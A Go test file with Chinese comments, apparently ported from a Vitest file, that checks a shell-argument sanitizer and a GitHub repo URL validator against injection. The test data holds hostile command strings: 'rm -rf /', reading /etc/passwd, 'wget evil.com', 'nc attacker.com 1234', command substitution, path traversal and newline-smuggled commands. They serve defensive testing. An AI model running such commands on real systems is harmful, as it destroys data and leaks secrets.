// Shell 参数与仓库 URL 注入防护测试（含真实 shell 集成用例）。
//
// 来源：core/util/sanitization.vitest.ts
package util

import (
	"os"
	"os/exec"
	"runtime"
	"strings"
	"testing"
)

func TestSanitizeShellArgumentEscapesMetacharacters(t *testing.T) {
	dangerous := []string{
		"; rm -rf /",
		"&& cat /etc/passwd",
		"|| wget evil.com",
		"| nc attacker.com 1234",
		"`whoami`",
		"$(whoami)",
		"$HOME/evil",
	}
	for _, input := range dangerous {
		result := SanitizeShellArgument(input)
		if result == "" {
			t.Errorf("SanitizeShellArgument(%q) returned empty", input)
		}
		if result == input {
			t.Errorf("SanitizeShellArgument(%q) unchanged", input)
		}
	}
}

func TestSanitizeShellArgumentHandlesSafeAndSpecial(t *testing.T) {
	for _, input := range []string{"agent-123", "my-agent", "simple-message"} {
		if got := SanitizeShellArgument(input); got != input {
			t.Errorf("safe input %q => %q", input, got)
		}
	}
	if got := SanitizeShellArgument("agent with spaces"); got == "" {
		t.Error("special input returned empty")
	}
	if got := SanitizeShellArgument(""); got == "" {
		t.Error("empty input returned empty")
	}
}

func TestValidateGitHubRepoURL(t *testing.T) {
	valid := []string{
		"linanwanttodo/TNT",
		"owner/repo",
		"owner-name/repo-name",
		"https://github.com/owner/repo",
		"git@github.com:owner/repo.git",
	}
	for _, input := range valid {
		if !ValidateGitHubRepoURL(input) {
			t.Errorf("ValidateGitHubRepoURL(%q) = false, want true", input)
		}
	}

	invalid := []string{
		"../../../etc/passwd",
		"owner/../evil",
		"owner/repo; rm -rf /",
		"owner/repo && cat /etc/passwd",
		"owner/repo || wget evil.com",
		"owner/repo | nc attacker",
		"owner/$(whoami)",
		"owner/`whoami`",
		"$EVIL/repo",
		"owner/repo > /dev/null",
		"owner/repo < /etc/passwd",
		"owner/repo\nrm -rf /",
		"owner/repo\rrm -rf /",
		"",
		"   ",
	}
	for _, input := range invalid {
		if ValidateGitHubRepoURL(input) {
			t.Errorf("ValidateGitHubRepoURL(%q) = true, want false", input)
		}
	}
}

func safeExec(t *testing.T, command string) string {
	t.Helper()
	cmd := exec.Command("/bin/sh", "-c", command)
	output, err := cmd.Output()
	if err != nil {
		if exitErr, ok := err.(*exec.ExitError); ok {
			return strings.TrimSpace(string(exitErr.Stderr))
		}
		return ""
	}
	return strings.TrimSpace(string(output))
}

func TestSanitizeShellArgumentIntegration(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("POSIX shell integration test")
	}
	if _, err := os.Stat("/bin/sh"); err != nil {
		t.Skip("/bin/sh not available")
	}

	cases := []string{
		"; echo INJECTED",
		"safe && echo INJECTED",
		"safe || echo INJECTED",
		"safe | echo INJECTED",
		"$(echo INJECTED)",
		"`echo INJECTED`",
		"message > /tmp/test.txt",
		"line1\necho INJECTED\nline3",
	}
	for _, malicious := range cases {
		sanitized := SanitizeShellArgument(malicious)
		result := safeExec(t, "echo "+sanitized)
		if malicious == "line1\necho INJECTED\nline3" {
			if !strings.Contains(result, "line1") || !strings.Contains(result, "line3") || !strings.Contains(result, "echo INJECTED") {
				t.Errorf("multiline result = %q", result)
			}
			continue
		}
		if result != malicious {
			t.Errorf("echo %s => %q, want %q", sanitized, result, malicious)
		}
	}

	t.Setenv("TEST_VAR", "EXPANDED")
	result := safeExec(t, "echo "+SanitizeShellArgument("$TEST_VAR"))
	if result != "$TEST_VAR" {
		t.Errorf("variable expansion = %q", result)
	}

	stashMessage := "TNT: Stashed before opening agent agent-123; rm -rf /"
	result = safeExec(t, "echo "+SanitizeShellArgument(stashMessage))
	if !strings.Contains(result, "agent-123; rm -rf /") || !strings.Contains(result, "TNT: Stashed before opening agent") {
		t.Errorf("stash message result = %q", result)
	}
	if strings.Count(result, "\n") != 0 {
		t.Errorf("stash message should stay one line: %q", result)
	}

	special := `test with spaces, quotes', and "more"`
	if got := safeExec(t, "echo "+SanitizeShellArgument(special)); got != special {
		t.Errorf("special chars = %q, want %q", got, special)
	}

	complex := "; $(whoami) && `date` || $HOME | cat > /dev/null"
	if got := safeExec(t, "echo "+SanitizeShellArgument(complex)); got != complex {
		t.Errorf("complex injection result = %q", got)
	}

	userInput := "Author: $(whoami) Date: `date`"
	if got := safeExec(t, "printf '%s' "+SanitizeShellArgument(userInput)); got != userInput {
		t.Errorf("printf result = %q", got)
	}

	// 空字符串不能导致 shell 语法错误。
	if got := safeExec(t, "echo "+SanitizeShellArgument("")); got != "" {
		t.Errorf("empty echo result = %q", got)
	}
}
